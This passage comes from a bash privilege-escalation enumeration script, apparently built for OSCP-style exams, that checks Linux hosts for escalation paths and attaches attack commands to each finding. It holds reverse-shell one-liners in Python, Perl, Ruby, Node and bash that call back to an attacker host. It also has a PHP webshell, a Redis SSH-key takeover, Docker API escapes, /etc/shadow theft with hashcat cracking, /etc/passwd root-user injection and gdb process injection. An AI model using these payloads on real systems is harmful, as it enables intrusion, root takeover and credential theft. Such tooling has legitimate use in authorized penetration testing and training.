    # Bash 4.0+ needed for associative arrays and some constructs.
    local bash_ver="${BASH_VERSINFO[0]}"
    if [ "$bash_ver" -lt 4 ] 2>/dev/null; then
        write_growl "Bash $BASH_VERSION detected — version 4.0+ recommended for full functionality"
    fi
    write_track "Bash version: $BASH_VERSION"
    write_track "Tools check complete"
}

# ==============================================================================
# 3. OSCP COMPLIANCE SELF-CHECK
#    Documents and asserts the exam-safety contract of the tool:
#    1. READ-ONLY: no files written/modified/executed on the target
#       (except the tool's own /tmp temp files, cleaned up on exit)
#    2. No automated exploitation: all exploit commands are COMMENTS only
#    3. No credential extraction: reports WHERE creds might be, never dumps them
#    4. No network calls: never reaches out to external servers
#    5. No package installation: zero deps beyond standard Linux utilities
# ==============================================================================
# ==============================================================================
# P13: COMPILER / INTERPRETER AVAILABILITY
#   Safety invariant: read-only. Only probes `command -v` and `--version`
#   output of compilers/interpreters already on the target. Writes nothing.
# ==============================================================================
enum_gcc_availability() {
    write_section "P13: COMPILER + INTERPRETER AVAILABILITY"
    check_budget || return 0

    # --- 13A: C compilers + make (needed to build kernel exploits on target) --
    local cc_found="" tool
    for tool in gcc cc clang; do
        if command -v "$tool" >/dev/null 2>&1; then
            cc_found="$cc_found $tool"
            write_track "Compiler present: $tool ($(command -v "$tool"))"
        fi
    done

    local make_found=0
    command -v make >/dev/null 2>&1 && { make_found=1; write_track "make present: $(command -v make)"; }

    if [ -z "$cc_found" ]; then
        write_growl "No C compiler (gcc/cc/clang) on target"
        # LOW finding — this is operator guidance, not a vuln. Cross-compile on Kali.
        add_finding "P13" "NO_COMPILER_ON_TARGET" "LOW" 20 \
            "No compiler on target (gcc/cc/clang absent)" \
            "Kernel/C exploits requiring compilation will NOT build here" \
            "# Cross-compile kernel exploits on Kali and transfer the binary:\n#   gcc -o exploit exploit.c            # on Kali (watch glibc/arch mismatch)\n#   gcc -static -o exploit exploit.c    # static build to avoid lib version issues\n#   file exploit                        # confirm arch matches target (uname -m)\n# Then transfer: python3 -m http.server 80  (Kali)  /  wget http://<LHOST>/exploit (target)"
    else
        write_track "Compilation possible on target:${cc_found}$( [ "$make_found" -eq 1 ] && echo ' make' )"
        add_finding "P13" "COMPILER_PRESENT" "INFO" 10 \
            "Compiler available on target:${cc_found}" \
            "Kernel/C exploits can be compiled directly on the target" \
            "# gcc -o exploit exploit.c && ./exploit    # (only as LAST RESORT on OSCP)"
    fi

    # --- 13B: python3 version (Copy Fail CVE-2026-31431 needs Python >= 3.10) ---
    check_budget || return 0
    local py_bin py_ver py_major py_minor
    for py_bin in python3 python; do
        command -v "$py_bin" >/dev/null 2>&1 || continue
        py_ver="$("$py_bin" -c 'import sys;print("%d.%d"%sys.version_info[:2])' 2>/dev/null)"
        [ -z "$py_ver" ] && py_ver="$("$py_bin" --version 2>&1 | awk '{print $2}' | cut -d. -f1,2)"
        [ -z "$py_ver" ] && continue
        write_track "$py_bin version: $py_ver ($(command -v "$py_bin"))"
        py_major="${py_ver%%.*}"; py_minor="${py_ver#*.}"; py_minor="${py_minor%%.*}"
        [[ "$py_major" =~ ^[0-9]+$ && "$py_minor" =~ ^[0-9]+$ ]] || continue
        if [ "$py_major" -gt 3 ] || { [ "$py_major" -eq 3 ] && [ "$py_minor" -ge 10 ]; }; then
            add_finding "P13" "PYTHON_COPY_FAIL_CAPABLE" "INVESTIGATE" 60 \
                "$py_bin $py_ver (>= 3.10) — Copy Fail CVE-2026-31431 possible" \
                "Python 3.10+ present; Copy Fail (CVE-2026-31431) needs Python 3.10+" \
                "# Verify exact patch level and PoC preconditions before attempting CVE-2026-31431\n# $py_bin --version"
        else
            write_track "$py_bin $py_ver < 3.10 — Copy Fail CVE-2026-31431 not applicable"
        fi
        break
    done
    command -v python3 >/dev/null 2>&1 || command -v python >/dev/null 2>&1 || \
        write_track "No python3/python interpreter found on target"
}

# ==============================================================================
# P14: WRITABLE DIRECTORY EXEC PERMISSIONS (noexec mount detection)
#   Safety invariant: read-only. Parses `mount`/`/proc/mounts` and does a
#   non-destructive stat on candidate dirs. Writes/executes nothing.
#   Lesson: live box had /tmp mounted noexec — scripts there would not run.
# ==============================================================================
enum_tmp_permissions() {
    write_section "P14: WRITABLE DIR EXEC FLAGS (noexec)"
    check_budget || return 0

    local mounts
    mounts="$(cat /proc/mounts 2>/dev/null || mount 2>/dev/null)"
    [ -z "$mounts" ] && { write_growl "Could not read mount table"; track_gap "P14: mount table unreadable"; return 1; }

    local dir line mnt opts noexec_dirs="" exec_writable=""
    for dir in /tmp /dev/shm /var/tmp /run/shm; do
        [ -d "$dir" ] || continue
        # Find the most specific mount line governing this dir.
        line="$(printf '%s\n' "$mounts" | awk -v d="$dir" '$2==d {last=$0; found=1} END{if(found) print last; else exit 1}' 2>/dev/null)"
        if [ -z "$line" ]; then
            # Dir has no dedicated mount — inherits parent (usually / , typically exec).
            if [ -w "$dir" ]; then
                write_track "$dir: writable, no dedicated mount (inherits parent, usually exec)"
                exec_writable="$exec_writable $dir"
            fi
            continue
        fi
        opts="$(printf '%s' "$line" | awk '{print $4}')"
        if printf '%s' ",$opts," | grep -q ',noexec,'; then
            noexec_dirs="$noexec_dirs $dir"
            write_growl "$dir mounted NOEXEC (opts: $opts) — scripts/binaries here will NOT execute"
        else
            [ -w "$dir" ] && exec_writable="$exec_writable $dir"
            write_track "$dir: exec allowed (opts: $opts)"
        fi
    done

    if [ -n "$noexec_dirs" ]; then
        add_finding "P14" "NOEXEC_WRITABLE_DIR" "LOW" 25 \
            "noexec on:${noexec_dirs}" \
            "Common staging dirs are mounted noexec — transferred binaries/scripts will not run from them" \
            "# Use a writable+exec dir instead. Known-exec candidates on this box:${exec_writable:- (none confirmed)}\n# Fallbacks to test:  /opt   /home/<user>   /var/lib/<svc>   /dev/shm (if exec)\n# Interpreter bypass (no exec bit needed):  bash script.sh   /lib/ld-linux.so.2 ./binary\n# Or run from the exec dir found above:  cp payload /opt/ && /opt/payload"
    else
        write_track "No noexec on standard staging dirs — /tmp etc. can execute normally"
    fi
}

# ==============================================================================
# P15: WEBMIN DETECTION
#   Safety invariant: read-only. Probes known Webmin paths, listening port,
#   and version file. No exploitation, no network calls.
#   Lesson: live box had a /tmp/.webmin working directory.
# ==============================================================================
enum_webmin_detection() {
    write_section "P15: WEBMIN DETECTION"
    check_budget || return 0

    local found=0 wpath wver="" vfile
    local -a webmin_paths=(
        /etc/webmin /usr/share/webmin /usr/libexec/webmin /opt/webmin
        /tmp/.webmin /var/webmin /usr/local/webmin
    )
    for wpath in "${webmin_paths[@]}"; do
        [ -e "$wpath" ] || continue
        found=1
        write_sniff "Webmin path present: $wpath"
    done

    # Version from the standard version file, if readable.
    for vfile in /etc/webmin/version /usr/share/webmin/version /opt/webmin/version; do
        [ -r "$vfile" ] || continue
        wver="$(head -n1 "$vfile" 2>/dev/null | tr -d '[:space:]')"
        [ -n "$wver" ] && { write_track "Webmin version: $wver"; found=1; break; }
    done

    # Listening on 10000 (default) is a strong signal even without readable files.
    local listen
    listen="$(ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null)"
    if printf '%s' "$listen" | grep -Eq '[:.]10000[[:space:]]'; then
        write_sniff "Service listening on tcp/10000 (Webmin default port)"
        found=1
    fi
    # Running process.
    if ps -ef 2>/dev/null | grep -i '[m]iniserv.pl\|[w]ebmin' >/dev/null 2>&1; then
        write_sniff "Webmin process (miniserv.pl) running"
        found=1
    fi

    [ "$found" -eq 0 ] && { write_track "No Webmin indicators found"; return 1; }

    # Score: higher when we have a confirmed version to match against a CVE.
    local wscore=55
    [ -n "$wver" ] && wscore=70
    add_finding "P15" "WEBMIN_DETECTED" "HIGH" "$wscore" \
        "Webmin present${wver:+ (version $wver)}" \
        "Webmin found on target — multiple RCE/privesc CVEs by version" \
        "# Identify exact version, then check known CVEs (confirm version before use):\n#   1.890-1.920  CVE-2019-15107  unauthenticated RCE (SourceForge backdoor)\n#   <= 1.990  CVE-2022-0824 + CVE-2022-0829  package_updates RCE / auth bypass (post-auth)\n#   1.973-1.984  CVE-2021-31760/31761/31762  CSRF/XSS/RCE chain\n# If running as root (common): any authenticated Webmin command runs as root.\n#   Check:  ps -ef | grep miniserv   and   cat /etc/webmin/miniserv.conf (user= line)\n# Local creds:  /etc/webmin/miniserv.users   (user:crypt-hash)"
}

# ==============================================================================
# P16: adm GROUP — /var/log READ ACCESS
#   Safety invariant: read-only. Checks group membership and lists log
#   readability. Does not dump credentials — only points at where to look.
# ==============================================================================
enum_adm_group() {
    write_section "P16: adm GROUP / LOG READ ACCESS"
    check_budget || return 0

    if ! printf '%s' " $_HPE_GROUPS " | grep -q ' adm '; then
        write_track "User $_HPE_USER not in 'adm' group"
        return 1
    fi

    write_bite "User $_HPE_USER is in the 'adm' group — read access to /var/log/"
    # Confirm at least one sensitive log is actually readable (membership can be stale).
    local readable="" lf
    for lf in /var/log/auth.log /var/log/secure /var/log/syslog /var/log/messages \
              /var/log/apache2/access.log /var/log/apache2/error.log \
              /var/log/httpd/access_log /var/log/nginx/access.log /var/log/mysql/mysql.log; do
        [ -r "$lf" ] && readable="$readable $lf"
    done

    add_finding "P16" "ADM_GROUP_LOG_READ" "HIGH" 75 \
        "adm group membership → /var/log read access" \
        "adm can read system/service logs that frequently leak passwords, tokens, URLs with creds, and usernames typed into the wrong field" \
        "# Hunt creds/tokens across readable logs (read-only):\n#   grep -riE 'pass(word|wd)?=|secret|token|api[_-]?key|authorization: ' /var/log/ 2>/dev/null\n#   grep -riE 'curl .+:.+@|https?://[^ ]+:[^ ]+@' /var/log/ 2>/dev/null     # creds in URLs\n#   grep -i 'FAILED su\\|sudo:.*COMMAND\\|accepted password' /var/log/auth.log 2>/dev/null\n# Password typed at a username prompt shows up in auth logs in cleartext.\n# Readable now:${readable:- (verify manually)}"
}

# ==============================================================================
# P17: APACHE CONFIG / DOCUMENTROOT
#   Safety invariant: read-only. Reads config + version, stats DocumentRoot,
#   checks .htpasswd readability and mod_cgi. No files created.
# ==============================================================================
enum_apache_configs() {
    write_section "P17: APACHE WEB SERVER"
    check_budget || return 0

    # Is Apache even here?
    local apache_bin="" running=0
    for b in apache2 httpd apache2ctl apachectl; do
        command -v "$b" >/dev/null 2>&1 && apache_bin="$b" && break
    done
    ps -ef 2>/dev/null | grep -iE '[a]pache2|[h]ttpd' >/dev/null 2>&1 && running=1
    if [ -z "$apache_bin" ] && [ "$running" -eq 0 ] && [ ! -d /etc/apache2 ] && [ ! -d /etc/httpd ]; then
        write_track "Apache not detected"
        return 1
    fi
    write_sniff "Apache detected (bin=${apache_bin:-none} running=$running)"

    # --- 17A: version → CVE pointer -----------------------------------------
    local aver=""
    if [ -n "$apache_bin" ]; then
        aver="$("$apache_bin" -v 2>/dev/null | awk -F'[/ ]' '/version/{print $4; exit}')"
    fi
    [ -z "$aver" ] && aver="$(head -n1 /etc/apache2/*release* 2>/dev/null)"
    if [ -n "$aver" ]; then
        write_track "Apache version: $aver"
        add_finding "P17" "APACHE_VERSION" "INFO" 15 \
            "Apache $aver" \
            "Match version against known CVEs" \
            "# searchsploit apache $aver\n# Notable: CVE-2021-41773 / CVE-2021-42013 (2.4.49/2.4.50 path traversal + RCE if mod_cgi on)\n#          CVE-2024-38475 (mod_rewrite), CVE-2023-25690 (mod_proxy smuggling)"
    fi

    # --- 17B: DocumentRoot(s) writable ---------------------------------------
    check_budget || return 0
    local cfgdir docroots="" dr
    for cfgdir in /etc/apache2 /etc/httpd /usr/local/apache2/conf; do
        [ -d "$cfgdir" ] || continue
        docroots="$docroots $(grep -rhiE '^[[:space:]]*DocumentRoot' "$cfgdir" 2>/dev/null | awk '{gsub(/"/,"",$2); print $2}')"
    done
    docroots="$(printf '%s\n' $docroots | sort -u)"
    [ -z "$docroots" ] && docroots="/var/www/html /var/www /srv/www"
    for dr in $docroots; do
        [ -d "$dr" ] || continue
        if [ -w "$dr" ] || [ -n "$(safe_find 5 "$dr" -maxdepth 2 -writable -type d -print 2>/dev/null | head -n1)" ]; then
            write_bite "Writable DocumentRoot area: $dr"
            add_finding "P17" "APACHE_DOCROOT_WRITABLE" "HIGH" 82 \
                "Writable web root: $dr" \
                "Drop a webshell to execute as the Apache user (www-data/apache), then local privesc" \
                "# Identify server-side language, then drop a shell as that user:\n#   echo '<?php system(\$_GET[0]); ?>' > $dr/sh.php    # (operator action — manual)\n#   curl 'http://<TARGET>/sh.php?0=id'\n# Then pivot: sudo -l as www-data, writable services, SUID, etc."
        else
            write_track "DocumentRoot not writable: $dr"
        fi
    done

    # --- 17C: .htpasswd readable ---------------------------------------------
    check_budget || return 0
    local hp
    while IFS= read -r hp; do
        [ -z "$hp" ] && continue
        [ -r "$hp" ] || { write_track ".htpasswd present but not readable: $hp"; continue; }
        write_bite "Readable .htpasswd: $hp"
        add_finding "P17" "APACHE_HTPASSWD_READABLE" "HIGH" 76 \
            "Readable .htpasswd: $hp" \
            "Contains user:hash pairs — crack offline for credential reuse (SSH/sudo/web)" \
            "# cat $hp\n# hashcat: APR1 md5 = -m 1600 ; bcrypt \$2y = -m 3200 ; sha1 {SHA} = -m 300 (base64 first)\n# hashcat -m 1600 hash.txt /usr/share/wordlists/rockyou.txt"
    done < <(safe_find 8 /etc/apache2 /etc/httpd /var/www /srv -name '.htpasswd' -type f 2>/dev/null)

    # --- 17D: mod_cgi / mod_cgid enabled -------------------------------------
    check_budget || return 0
    local cgi_on=0
    if [ -n "$apache_bin" ] && "$apache_bin" -M 2>/dev/null | grep -qiE 'cgi(d)?_module'; then
        cgi_on=1
    elif ls /etc/apache2/mods-enabled/cgi*.load >/dev/null 2>&1; then
        cgi_on=1
    elif grep -rqiE 'LoadModule[[:space:]]+cgi' /etc/httpd /etc/apache2 2>/dev/null; then
        cgi_on=1
    fi
    if [ "$cgi_on" -eq 1 ]; then
        write_growl "mod_cgi/mod_cgid enabled — CGI scripts run as the Apache user"
        add_finding "P17" "APACHE_MOD_CGI_ENABLED" "INVESTIGATE" 60 \
            "mod_cgi/mod_cgid enabled" \
            "CGI dirs execute scripts as www-data/apache (sometimes root via suexec) — writable cgi-bin = RCE" \
            "# Find cgi-bin (often /usr/lib/cgi-bin, /var/www/cgi-bin); if writable, drop a .cgi/.sh:\n#   grep -riE 'ScriptAlias|cgi-bin' /etc/apache2 /etc/httpd 2>/dev/null\n# Also combine with CVE-2021-41773/42013 on 2.4.49/2.4.50 for pre-auth RCE."
    else
        write_track "mod_cgi/mod_cgid not detected as enabled"
    fi
}

# ==============================================================================
# P18: INTERNAL / LOCALHOST-ONLY LISTENERS
#   Safety invariant: read-only. Lists sockets via ss/netstat. No connections
#   opened, no network calls. Flags 127.0.0.1/::1-bound services not exposed
#   externally that become reachable after foothold (port-forward targets).
# ==============================================================================
enum_internal_ports() {
    write_section "P18: INTERNAL (LOCALHOST-ONLY) LISTENERS"
    check_budget || return 0

    local raw
    raw="$(ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null)"
    [ -z "$raw" ] && { write_growl "Could not enumerate listening sockets (ss/netstat missing)"; track_gap "P18: no ss/netstat"; return 1; }

    # Extract local address:port column robustly for both ss and netstat output.
    local line laddr lport lhostonly hits=0
    while IFS= read -r line; do
        case "$line" in
            *LISTEN*) : ;;
            *) continue ;;
        esac
        # Local address is the 4th field in ss, 4th in netstat -tlnp too.
        laddr="$(printf '%s' "$line" | awk '{for(i=1;i<=NF;i++) if($i ~ /:[0-9]+$/){print $i; exit}}')"
        [ -z "$laddr" ] && continue
        lport="${laddr##*:}"
        lhostonly=0
        case "$laddr" in
            127.0.0.1:*|127.*:*|::1:*|\[::1\]:*) lhostonly=1 ;;
            0.0.0.0:*|\*:*|:::*|\[::\]:*) lhostonly=0 ;;   # wire-exposed, usually already known
            *) lhostonly=0 ;;
        esac
        [ "$lhostonly" -eq 1 ] || continue
        hits=$((hits+1))

        local svc sc ref
        case "$lport" in
            3306) svc="MySQL/MariaDB";   sc=68; ref="# mysql -h 127.0.0.1 -u root            # try empty/weak pw after forward" ;;
            5432) svc="PostgreSQL";      sc=66; ref="# psql -h 127.0.0.1 -U postgres" ;;
            6379) svc="Redis";           sc=78; ref="# Redis (127.0.0.1) no auth -> root via SSH-key write (after local port-forward):\n#   ssh-keygen -t ed25519 -f ./rk -N ''\n#   (echo; echo; cat rk.pub; echo; echo) > k.txt\n#   cat k.txt | redis-cli -h 127.0.0.1 -x set x\n#   redis-cli -h 127.0.0.1 config set dir /root/.ssh/\n#   redis-cli -h 127.0.0.1 config set dbfilename authorized_keys\n#   redis-cli -h 127.0.0.1 save\n#   ssh -i ./rk root@<TARGET>          # or root@127.0.0.1 through the tunnel" ;;
            27017) svc="MongoDB";        sc=62; ref="# mongosh 127.0.0.1                      # often no auth" ;;
            11211) svc="Memcached";      sc=45; ref="# echo stats | nc 127.0.0.1 11211" ;;
            8080|8000|8443|8888) svc="Internal HTTP app"; sc=70; ref="# curl -s http://127.0.0.1:$lport/   # internal admin panel / API" ;;
            9200|9300) svc="Elasticsearch"; sc=55; ref="# curl -s http://127.0.0.1:$lport/_cat/indices" ;;
            2375|2376) svc="Docker API"; sc=92; ref="# Docker API on 127.0.0.1:$lport -> host root (after forwarding).\n#   Recon:  curl -s http://127.0.0.1:$lport/containers/json\n# VARIANT B (persistent SUID bash on host):\n#   curl -s -X POST -H 'Content-Type: application/json' -d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\",\"-c\",\"cp /bin/bash /host/tmp/rootbash; chmod +s /host/tmp/rootbash\"],\"HostConfig\":{\"Binds\":[\"/:/host\"]}}' http://127.0.0.1:$lport/containers/create?name=pe\n#   curl -s -X POST http://127.0.0.1:$lport/containers/pe/start    # then on host: /tmp/rootbash -p\n# VARIANT A (reverse shell): swap Cmd to [\"/bin/sh\",\"-c\",\"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"]  (nc -lvnp <LPORT>)" ;;
            5900|5901) svc="VNC";        sc=72; ref="# forward then: vncviewer 127.0.0.1:$lport" ;;
            3000) svc="Dev/Grafana app"; sc=60; ref="# curl -s http://127.0.0.1:3000/" ;;
            25|587) svc="SMTP (local)";  sc=35; ref="# nc 127.0.0.1 $lport" ;;
            *) svc="Unknown internal svc"; sc=48; ref="# curl -s http://127.0.0.1:$lport/   OR   nc 127.0.0.1 $lport" ;;
        esac
        write_sniff "Localhost-only listener: $laddr ($svc)"
        add_finding "P18" "INTERNAL_LISTENER" "INVESTIGATE" "$sc" \
            "$svc bound to $laddr (not externally exposed)" \
            "Service reachable only from the box — exploitable after foothold via SSH local port-forward / chisel / ligolo" \
            "$ref\n# ROOT PROCESS CORRELATION:\n# [TARGET] ss -tlnp | grep $lport\n# [TARGET] ps aux | grep <PID_from_ss>    (check if root)\n# If running as root with user-writable content:\n# [TARGET] find <WEBROOT> -writable -type f 2>/dev/null\n#\n# Reach it from Kali by forwarding:\n#   ssh -L $lport:127.0.0.1:$lport <user>@<TARGET>\n#   chisel client <LHOST>:<p> R:$lport:127.0.0.1:$lport"
    done <<< "$raw"

    [ "$hits" -eq 0 ] && write_track "No localhost-only listeners found (or all services externally bound)"
}

# ============================================================================

#   capabilities + privileged groups
# ============================================================================
# =============================================================================

#   enum_full_capabilities()  - full file-capabilities enumeration + scoring
#   enum_privileged_groups()  - dangerous secondary-group membership checks
#
# Relies on existing v1.6 helpers (must already be sourced):
#   add_finding <score> <title> <detail>
#   write_section <title>
#   write_track <line>      (neutral informational line)
#   write_bite <line>       (actionable / command line)
#   write_growl <line>      (high-severity warning line)
#   check_budget            (returns non-zero when time/scan budget is spent)
#   $_HPE_USER              (current username)
#   $_HPE_GROUPS            (space-separated list of the current user's groups)
#
# Implementation note: exploitation blocks are stored in single-quoted
# heredocs (delimiter quoted => NO shell expansion, so the payloads survive
# verbatim). The token __BIN__ is substituted with the real binary path and
# <LHOST> marks where the operator fills in their listener address.
# =============================================================================

# =============================================================================
# 1. enum_full_capabilities
# =============================================================================
enum_full_capabilities() {
    write_section "File Capabilities (full enumeration)"

    if ! command -v getcap >/dev/null 2>&1; then
        write_track "getcap not available (libcap2-bin not installed) - skipping capability scan"
        return 0
    fi

    # Walk the whole filesystem once; re-walking per capability would be waste.
    local _cap_raw
    _cap_raw="$(getcap -r / 2>/dev/null)"

    if [ -z "$_cap_raw" ]; then
        write_track "No file capabilities found on the filesystem"
        return 0
    fi

    local line bin caps caplist cap score detail bname d
    while IFS= read -r line; do
        [ -z "$line" ] && continue
        check_budget || { write_track "Budget exhausted - stopping capability scan"; break; }

        # getcap output variants:
        #   /usr/bin/python3.11 cap_setuid=ep
        #   /usr/bin/python3.11 = cap_setuid+ep
        bin="${line%% *}"
        caps="${line#* }"
        caps="${caps# = }"
        caps="${caps#= }"
        [ -e "$bin" ] || continue
        bname="$(basename "$bin")"

        # Several caps may be joined by commas: cap_net_raw,cap_net_admin+ep
        caplist="${caps%%[=+]*}"

        local _ifs_save="$IFS"
        IFS=','
        # shellcheck disable=SC2206
        local cap_arr=($caplist)
        IFS="$_ifs_save"

        for cap in "${cap_arr[@]}"; do
            cap="$(printf '%s' "$cap" | tr '[:upper:]' '[:lower:]')"
            cap="${cap// /}"
            [ -z "$cap" ] && continue

            score=0
            detail=""

            case "$cap" in
                cap_setuid)          score=95; detail="$(_cap_exploit_setuid "$bin" "$bname")" ;;
                cap_dac_read_search) score=85; detail="$(_cap_exploit_dac_read "$bin" "$bname")" ;;
                cap_dac_override)    score=90; detail="$(_cap_exploit_dac_override "$bin" "$bname")" ;;
                cap_sys_ptrace)      score=88; detail="$(_cap_exploit_ptrace "$bin" "$bname")" ;;
                cap_sys_admin)       score=90; detail="$(_cap_exploit_sys_admin "$bin" "$bname")" ;;
                cap_chown)           score=80; detail="$(_cap_exploit_chown "$bin" "$bname")" ;;
                cap_fowner)          score=80; detail="$(_cap_exploit_fowner "$bin" "$bname")" ;;
                cap_net_raw)         score=55; detail="$(_cap_exploit_net_raw "$bin" "$bname")" ;;
                cap_net_bind_service) score=30; detail="$(_cap_exploit_net_bind "$bin" "$bname")" ;;
                cap_sys_module)      score=95; detail="cap_sys_module on $bin -> load an arbitrary kernel module (insmod a malicious .ko for ring-0 control)." ;;
                *)                   score=25; detail="Capability $cap present on $bin. Not in the high-value danger table; review GTFOBins and 'man 7 capabilities' for abuse paths." ;;
            esac

            write_growl "[$cap] $bin (score $score)"
            while IFS= read -r d; do
                [ -n "$d" ] && write_bite "$d"
            done <<< "$detail"

            add_finding "P19" "CAP_${cap^^}" "$score" "$bin has $cap" "$detail" ""
        done
    done <<< "$_cap_raw"

    return 0
}

# --- per-capability exploitation builders ------------------------------------

_cap_exploit_setuid() {
    local bin="$1" bname="$2" body
    case "$bname" in
        python*|python)
            body="$(cat <<'EOF'
cap_setuid on interpreter __BIN__ -> instant UID 0.
VARIANT_A (SUID shell): __BIN__ -c 'import os; os.setuid(0); os.system("/bin/bash -p")'
VARIANT_B (reverse shell): __BIN__ -c 'import os,socket,pty;os.setuid(0);s=socket.socket();s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
EOF
)" ;;
        perl)
            body="$(cat <<'EOF'
cap_setuid on interpreter __BIN__ -> instant UID 0.
VARIANT_A (SUID shell): __BIN__ -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
VARIANT_B (reverse shell): __BIN__ -e 'use POSIX qw(setuid);POSIX::setuid(0);use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in(<LPORT>,inet_aton("<LHOST>")));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec "/bin/bash -i";'
EOF
)" ;;
        ruby)
            body="$(cat <<'EOF'
cap_setuid on interpreter __BIN__ -> instant UID 0.
VARIANT_A (SUID shell): __BIN__ -e 'Process::Sys.setuid(0); exec "/bin/bash -p"'
VARIANT_B (reverse shell): __BIN__ -rsocket -e 'Process::Sys.setuid(0);s=TCPSocket.open("<LHOST>",4444);exec "/bin/bash -i <&3 >&3 2>&3" ,3=>s' 2>/dev/null || echo "   (use VARIANT_A then connect manually)"
EOF
)" ;;
        node|nodejs)
            body="$(cat <<'EOF'
cap_setuid on interpreter __BIN__ -> instant UID 0.
VARIANT_A (SUID shell): __BIN__ -e 'process.setuid(0); require("child_process").execSync("/bin/bash -p",{stdio:"inherit"})'
VARIANT_B (reverse shell): __BIN__ -e 'process.setuid(0);var s=require("net").connect(<LPORT>,"<LHOST>",()=>{var p=require("child_process").spawn("/bin/bash",["-i"]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s)})'
EOF
)" ;;
        *)
            # COMPILED binary carrying cap_setuid. No scripting entry point, so
            # abuse depends on the binary's own functionality.
            body="$(cat <<'EOF'
cap_setuid on COMPILED binary __BIN__ -> the binary runs with the ability to drop to UID 0.
Interpreter payloads do not apply. Determine abuse from the binary itself:
  1. Check GTFOBins for __BNAME__ (many utilities expose a shell/exec path).
  2. If it execs a helper or reads a config/PATH-resolved file, hijack that.
  3. VARIANT_B (reverse shell) only if the binary can exec an arbitrary command.
If the binary can spawn a shell at all, it spawns it as root because setuid(0) succeeds.
EOF
)"
            body="${body//__BNAME__/$bname}" ;;
    esac
    body="${body//__BIN__/$bin}"
    body="${body//<LHOST>/<LHOST>}"
    printf '%s\n' "$body"
}

_cap_exploit_dac_read() {
    local bin="$1" bname="$2" readcmd body
    # cap_dac_read_search bypasses read & directory-search permission checks:
    # you can read ANY file regardless of mode. Build the read command per tool.
    case "$bname" in
        tar)     readcmd='__BIN__ cf /dev/stdout /etc/shadow | tar xf - -O 2>/dev/null' ;;
        base64)  readcmd='__BIN__ /etc/shadow | base64 -d' ;;
        openssl) readcmd='__BIN__ enc -in /etc/shadow -base64 | openssl enc -d -base64' ;;
        cat)     readcmd='__BIN__ /etc/shadow' ;;
        head)    readcmd='__BIN__ -c 100000 /etc/shadow' ;;
        xxd)     readcmd='__BIN__ /etc/shadow | xxd -r' ;;
        cp)      readcmd='__BIN__ /etc/shadow /tmp/.s && cat /tmp/.s' ;;
        gdb)     readcmd='__BIN__ -nx -ex "dump binary memory /tmp/.s 0 0" -ex quit (see cap_sys_ptrace instead)' ;;
        *)       readcmd='__BIN__ <reads-file-here> /etc/shadow   # adapt to how __BNAME__ outputs file contents' ;;
    esac
    body="$(cat <<'EOF'
cap_dac_read_search on __BIN__ -> read ANY file on the system (read + dir-search checks bypassed).
VARIANT_A (loot /etc/shadow): __READ__
  Then crack: hashcat -m 1800 shadow.hashes /usr/share/wordlists/rockyou.txt   (-m 1800 = sha512crypt $6$)
Other high-value targets with the same technique:
  /etc/shadow  (password hashes)   /root/.ssh/id_rsa  (root SSH key -> direct login)
  /root/.ssh/authorized_keys       /etc/sudoers / /etc/sudoers.d/*  (sudo rules)
  /home/*/.ssh/id_rsa  (user keys)  any app/db credential files (0600 root-only)
Note: this capability does NOT grant write. It is pure read, but reading root's
private key or a crackable hash is usually enough for a full escalation.
EOF
)"
    body="${body//__READ__/$readcmd}"
    body="${body//__BNAME__/$bname}"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_dac_override() {
    local bin="$1" bname="$2" writecmd body
    # cap_dac_override bypasses write permission checks: write ANY file.
    case "$bname" in
        tee)  writecmd='echo "hacker:\$1\$xyz\$...:0:0:root:/root:/bin/bash" | __BIN__ -a /etc/passwd' ;;
        dd)   writecmd='printf "..." | __BIN__ of=/etc/passwd conv=notrunc oflag=append 2>/dev/null' ;;
        cp)   writecmd='__BIN__ /tmp/evil_passwd /etc/passwd   # overwrite with a crafted file' ;;
        vim*|vi) writecmd='__BIN__ /etc/passwd   # edit directly, perms are ignored' ;;
        *)    writecmd='__BIN__ <writes-here> /etc/passwd   # adapt to how __BNAME__ writes a file' ;;
    esac
    body="$(cat <<'EOF'
cap_dac_override on __BIN__ -> write ANY file (write-permission checks bypassed).
VARIANT_A (add a root user to /etc/passwd):
  1) Generate hash:  openssl passwd -1 Passw0rd!      (gives $1$...$...)
  2) Append line:    __WRITE__
     Target line format -> hacker:HASH:0:0:root:/root:/bin/bash
  3) Switch user:    su hacker   (password: Passw0rd!) -> UID 0 shell
VARIANT_B (SUID bash / root key):
  - Append your pubkey to /root/.ssh/authorized_keys, then ssh root@localhost
  - Or write a root cron job to /etc/cron.d/x that runs 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash'
    (chmod itself needs cap_fowner/root, so prefer the /etc/passwd or SSH-key path).
Note: cap_dac_override bypasses the mode bits but NOT ownership; it is write-anywhere.
EOF
)"
    body="${body//__WRITE__/$writecmd}"
    body="${body//__BNAME__/$bname}"
    body="${body//__BIN__/$bin}"
    printf '%s\n' "$body"
}

_cap_exploit_ptrace() {
    local bin="$1" bname="$2" body
    body="$(cat <<'EOF'
cap_sys_ptrace on __BIN__ -> attach to and inject code into ANY process, including root-owned ones.
Pre-req: /proc/sys/kernel/yama/ptrace_scope should be 0 (or the cap lets you attach regardless on many kernels).
VARIANT_A (GDB injection into a root process):
  1) Find a root process to hijack:   ps -eo pid,user,comm | awk '$2=="root"{print}'
     Good targets: a long-lived root daemon (cron, sshd child, a root-owned shell).
  2) Build a root reverse-shell one-liner (replace <LHOST>):
     RS='bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"'
  3) Inject with gdb using __BIN__ as the ptrace-capable attacher:
     __BIN__ -p <ROOT_PID> -batch \
       -ex 'call (void)system("bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"")' \
       -ex detach -ex quit
     (If __BNAME__ is not gdb, it still satisfies the capability requirement -
      use the system's gdb binary to perform the actual call injection.)
VARIANT_B (SUID bash via injected process):
